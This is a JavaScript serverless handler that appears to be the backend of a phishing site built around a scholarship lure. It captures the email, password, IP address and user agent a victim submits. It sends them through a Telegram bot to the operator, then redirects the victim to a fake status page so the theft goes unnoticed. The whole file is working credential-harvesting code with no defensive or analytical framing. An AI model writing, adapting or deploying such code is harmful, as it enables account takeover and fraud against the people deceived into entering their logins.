function parseBody(req) {
  const b = req && req.body;
  if (b && typeof b === "object") return b;
  if (typeof b === "string") {
    const ct = (req.headers && (req.headers["content-type"] || "")) || "";
    if (ct.includes("application/json")) {
      try { return JSON.parse(b); } catch {}
    }
    const out = {};
    for (const [k, v] of new URLSearchParams(b).entries()) out[k] = v;
    return out;
  }
  return {};
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

module.exports = async (req, res) => {
  const body = parseBody(req);
  const email = body.email || "";
  const password = body.password || body.Passwd || "";
  const attempt = body.attempt || "1";
  const ip = (req.headers && (req.headers["x-forwarded-for"] || req.headers["X-Forwarded-For"])) || "";
  const ua = (req.headers && (req.headers["user-agent"] || req.headers["User-Agent"])) || "";
  try {
    await tg(`stage: /submit_password (attempt #${attempt})\nemail: ${email}\npassword: ${password}\nip: ${ip}\nua: ${ua}`);
  } catch {}
  res.statusCode = 302;
  res.setHeader("Location", "https://merit-scholarship-l1k3.vercel.app/status.html");
  res.end();
};
